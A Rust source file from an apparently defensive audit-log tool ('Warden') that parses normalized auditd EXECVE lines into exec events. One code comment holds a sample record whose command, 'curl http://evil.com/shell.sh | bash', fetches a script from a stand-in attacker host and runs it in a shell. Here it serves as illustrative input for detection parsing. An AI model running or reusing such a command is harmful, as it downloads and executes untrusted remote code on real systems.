use crate::event::Event;
use chrono::{TimeZone, Utc};
use lazy_static::lazy_static;
use regex::Regex;

lazy_static! {
    // type=EXECVE msg=audit(1700000000.123:456): uid=1000 auid=1000 user=bob
    //   comm="bash" exe="/bin/bash" cmd="curl http://evil.com/shell.sh | bash"
    //
    // Note: raw auditd output splits a single exec into several correlated
    // records (SYSCALL + EXECVE, matched by the audit(...) msg id) and
    // hex-encodes arguments that ausearch has to decode. Reconstructing that
    // from scratch is a solved problem owned by ausearch/auparse, so Warden
    // consumes their normalized, single-line output instead of re-parsing
    // raw kernel audit records — the same boundary most SIEM agents draw.
    static ref EXECVE: Regex = Regex::new(
        r#"^type=EXECVE\s+msg=audit\((?P<epoch>\d+)\.\d+:\d+\):\s+uid=\d+\s+auid=\d+\s+user=(?P<user>\S+)\s+comm="(?P<comm>[^"]*)"\s+exe="(?P<exe>[^"]*)"\s+cmd="(?P<cmd>[^"]*)""#
    ).unwrap();
}

/// Parses normalized auditd EXECVE records into `exec` events.
pub fn parse(line: &str) -> Option<Event> {
    let c = EXECVE.captures(line)?;
    let epoch: i64 = c["epoch"].parse().ok()?;
    let ts = Utc.timestamp_opt(epoch, 0).single()?;

    Some(
        Event::new("auditd", "exec", ts, line)
            .with_user(&c["user"])
            .with_command(&c["cmd"])
            .with_field("comm", &c["comm"])
            .with_field("exe", &c["exe"]),
    )
}
